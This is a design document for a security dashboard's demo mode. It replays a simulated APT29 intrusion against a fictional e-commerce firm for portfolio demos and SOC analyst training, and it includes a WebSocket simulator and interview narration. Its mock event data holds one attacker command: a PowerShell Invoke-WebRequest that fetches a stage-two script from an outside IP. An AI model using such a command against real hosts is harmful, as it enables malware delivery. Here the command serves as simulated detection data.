# ThreatSaga — Demo Mode
**Version:** 1.0
**Date:** 2026-03-05
**Scope:** Portfolio demonstration system. Shows the full ThreatSaga platform in action using the CoffeeCommerce simulated attack campaign, with no dependency on live sensors.

---

## Purpose

Demo Mode exists for two audiences:

1. **Portfolio / interview reviews** — The platform runs fully end-to-end against simulated data. Every UI component behaves identically to production because simulation events use the same schema as live events. No mocked UI state, no hardcoded display values.

2. **SOC analyst training** — Analysts can replay realistic attack scenarios in a sandboxed environment, practise triage decisions, and review outcomes without risk to production systems.

---

## Demo Scenarios

### Scenario 1: CoffeeCommerce Supply Chain Attack

The primary demo scenario. A nation-state actor targets a fictional e-commerce company ("CoffeeCommerce") via a spearphishing campaign, moves laterally through the network, triggers a honeypot, and attempts to reach a crown-jewel database.

**Attack timeline:**

| T+ | Event | Event Type |
|----|-------|-----------|
| 0s | Phishing email opened on MARKETING-PC-03. Suricata detects C2 beacon. | `alert` — T1566.001, critical |
| 45s | Wazuh detects PowerShell execution: `Invoke-WebRequest` to attacker C2 IP | `endpoint_event` — risk_score 74 |
| 90s | Intruder Tracker: lateral movement MARKETING-PC-03 → WEB-01 via SMB | `intruder_movement` — confidence 0.77 |
| 180s | Lateral movement WEB-01 → INTERNAL-FILE-SRV | `intruder_movement` — confidence 0.82 |
| 240s | Wazuh: credential dump attempt on INTERNAL-FILE-SRV | `endpoint_event` — risk_score 91 |
| 300s | Attacker enters DEC-SSH-01 (honeypot). Honeypot triggered. | `decoy_trigger` — confidence 0.99 |
| 360s | Threat actor matched: APT29 (confidence 0.84) | `threat_actor_match` |
| 420s | Lateral movement attempt toward DB-CROWN-01 (crown-jewel) | `intruder_movement` — confidence 0.71 |
| 480s | Asset risk update: DB-CROWN-01 compromise probability 0.67 | `asset_risk_update` |
| 540s | Alert burst: 3 high-severity alerts fire simultaneously | 3x `alert` — high |
| 600s | Attacker goes silent (signal lost) | No new events — signal lost timer begins |
| 720s | Session auto-closes: signal lost > 120s | `session_close` — close_reason: signal_lost |

**Total scenario duration:** 12 minutes at 1x speed. Supported speeds: 1x, 2x, 5x.

**What the analyst sees in NIGHTWATCH:**
- T+0: First alert card appears in Triage Console with P1 severity stripe
- T+90: `IntruderPresenceMap` activates — attacker node (red hexagon) appears at MARKETING-PC-03
- T+180: Animated edge drawn from MARKETING-PC-03 → WEB-01. Attacker particle traverses.
- T+300: Honeypot triggered — panel border turns amber, toast fires, attacker node moves to DEC-SSH-01
- T+360: ThreatActorPanel populates with APT29 profile
- T+420: Crown-jewel proximity — panel escalates to critical glass state, predicted path dashed line appears
- T+540: Alert burst — Triage Console fills, threat level upgrades to HIGH in CommandStrip
- T+600: Attacker node begins ghost degradation — opacity drops, "?" overlay appears
- T+720: IntruderPresenceMap mini-indicator shows "SIGNAL LOST"

---

## Dashboard Mode Switch

The CommandStrip (Zone Alpha) exposes three shift modes: `MONITORING`, `INVESTIGATION`, and `DEMO`.

```typescript
// In CommandStrip props
shiftMode: 'monitoring' | 'investigation' | 'demo'
```

When `shiftMode === 'demo'`:
- A `[DEMO]` badge appears in Zone Alpha, styled in `--ts-accent-cyan` at 60% opacity
- All event data carries `data_source: 'simulation'`
- UI elements show `[SIM]` badges on simulation nodes/edges in `IntruderPresenceMap`
- Real live events (if any sensors are running) continue to appear without `[SIM]` markers
- Demo Mode does NOT disable any real alerts — analysts can respond to real events during a demo session

```
CommandStrip mode indicator:
┌──────────────────────────────────────────────────────────┐
│ THREATSAGA   [5c][12h][47m]  ELEVATED  [SIM] ━━━━━━━━━━ │
│                               ↑ Demo active badge         │
└──────────────────────────────────────────────────────────┘
```

---

## Demo Mode Activation

**UI flow:**
1. Admin user opens Command Menu (keyboard shortcut or top-right menu)
2. Selects "Start Demo Mode"
3. Chooses scenario: `coffeecommerce` (more to follow)
4. Chooses speed: 1x / 2x / 5x
5. Dashboard transitions — `[DEMO]` badge appears in Alpha

**API call:**
```
POST /api/v1/demo/start
Authorization: Bearer {admin_jwt}
Content-Type: application/json

{
  "scenario": "coffeecommerce",
  "speed_multiplier": 2,
  "auto_stop": true
}
```

**Response:**
```json
{
  "demo_session_id": "DEMO-001",
  "started_at": "2026-03-05T14:00:00Z",
  "scenario": "coffeecommerce",
  "estimated_duration_seconds": 360,
  "websocket_channel": "wss://localhost:8080/ws/events"
}
```

**Stop:**
```
POST /api/v1/demo/stop
{ "demo_session_id": "DEMO-001" }
```

Stopping Demo Mode clears all simulation events from the UI. Real events remain.

---

## WebSocket Simulator

### File: `tools/ws-simulator.js`

A lightweight Node.js service that replays `mock-events.json` over WebSocket. This is the only infrastructure required to run a full portfolio demo with zero external dependencies.

```javascript
// tools/ws-simulator.js
import { WebSocketServer } from 'ws';
import { readFileSync } from 'fs';
import { randomUUID } from 'crypto';

const SCENARIOS = {
  coffeecommerce: JSON.parse(readFileSync('./mock-events.json', 'utf8')),
};

export function startSimulator({ port = 8080, scenario = 'coffeecommerce', speed = 1 } = {}) {
  const wss = new WebSocketServer({ port });
  const events = SCENARIOS[scenario];
  let sequence = 0;

  wss.on('connection', (ws) => {
    console.log('[DEMO] Client connected');

    // Send replay_start handshake
    ws.send(JSON.stringify({ type: 'replay_start', scenario, speed, sequence: sequence++ }));

    // Replay events at adjusted timing
    let replayTimeout;
    events.forEach(({ relative_time_seconds, event }) => {
      const delay = (relative_time_seconds * 1000) / speed;
      replayTimeout = setTimeout(() => {
        if (ws.readyState !== ws.OPEN) return;
        const msg = {
          type: 'event',
          payload: {
            ...event,
            event_id: randomUUID(),                 // Fresh ID per replay
            timestamp: new Date().toISOString(),    // Live timestamp
            data_source: 'simulation',
          },
          sequence: sequence++,
          lag_ms: 0,
        };
        ws.send(JSON.stringify(msg));
      }, delay);
    });

    // Send heartbeats every 5s
    const heartbeatInterval = setInterval(() => {
      if (ws.readyState === ws.OPEN) {
        ws.send(JSON.stringify({ type: 'heartbeat', sequence: sequence++ }));
      }
    }, 5000);

    ws.on('close', () => {
      clearTimeout(replayTimeout);
      clearInterval(heartbeatInterval);
      console.log('[DEMO] Client disconnected');
    });

    ws.on('message', (data) => {
      const msg = JSON.parse(data.toString());
      if (msg.type === 'pause') { /* pause replay */ }
      if (msg.type === 'resume') { /* resume replay */ }
    });
  });

  console.log(`[DEMO] Simulator running on ws://localhost:${port}/ws/events`);
  console.log(`[DEMO] Scenario: ${scenario} | Speed: ${speed}x`);
}
```

**CLI usage:**
```bash
# Start demo at 2x speed
node tools/ws-simulator.js --speed 2 --scenario coffeecommerce

# Or via npm script (add to package.json)
npm run demo
```

---

## mock-events.json Structure

```json
[
  {
    "relative_time_seconds": 0,
    "label": "Initial phishing detection",
    "event": {
      "event_type": "alert",
      "schema_version": "1.0",
      "data_source": "simulation",
      "session_id": "ATK-22",
      "alert_id": "AL-87234",
      "severity": "critical",
      "technique": "T1566.001",
      "tactic": "TA0001",
      "source": "suricata",
      "asset": "MARKETING-PC-03",
      "asset_ip": "10.0.3.15",
      "confidence": 0.91,
      "threat_actor": "APT29",
      "fused_narrative": "APT29 — Spearphishing Attachment — MARKETING-PC-03 — Initial Access"
    }
  },
  {
    "relative_time_seconds": 45,
    "label": "PowerShell C2 beacon",
    "event": {
      "event_type": "endpoint_event",
      "schema_version": "1.0",
      "data_source": "simulation",
      "session_id": "ATK-22",
      "host": "MARKETING-PC-03",
      "host_ip": "10.0.3.15",
      "process": "powershell.exe",
      "process_id": 3421,
      "parent_process": "winword.exe",
      "command": "Invoke-WebRequest -Uri http://185.231.44.11/stage2.ps1 -OutFile C:\\Temp\\s.ps1",
      "risk_score": 74
    }
  }
]
```

Each event in the array has:
- `relative_time_seconds` — when to send it, relative to demo start
- `label` — human-readable annotation for debugging / interview narration
- `event` — the full `TelemetryEnvelope` payload

---

## Interview Narration Guide

When running the demo during a portfolio review:

| Moment | What to say |
|--------|-------------|
| T+0: First alert | "This is the initial detection — Suricata sees a C2 beacon from a spearphishing payload. The confidence is 0.91. The dashboard pre-computes the fused narrative so the analyst reads context, not raw fields." |
| T+90: Intruder map activates | "Now Wazuh and the intruder tracker confirm lateral movement. This panel — the Intruder Presence Layer — is unique to ThreatSaga. You're watching the attacker move through the network in real time." |
| T+300: Honeypot triggers | "The attacker just entered our decoy SSH service. That amber alert is the honeypot trigger. Confidence jumps to 0.99 — only a real attacker touches a decoy. The platform auto-escalates." |
| T+360: APT29 matched | "The Threat Engine correlates the observed TTPs against known actor profiles. APT29 matched at 84% confidence. The Intelligence Rail updates automatically — no analyst pivot required." |
| T+420: Crown-jewel proximity | "The attacker is moving toward our database server, which is flagged as a crown jewel. The interface escalates automatically — the predicted path appears. The analyst has 60 seconds to contain before the DB is reachable." |

---

*ThreatSaga Demo Mode v1.0 — 2026-03-05*
*Demo Mode proves the system runs. The schema is identical. The pipeline is identical. Only the data source changes.*
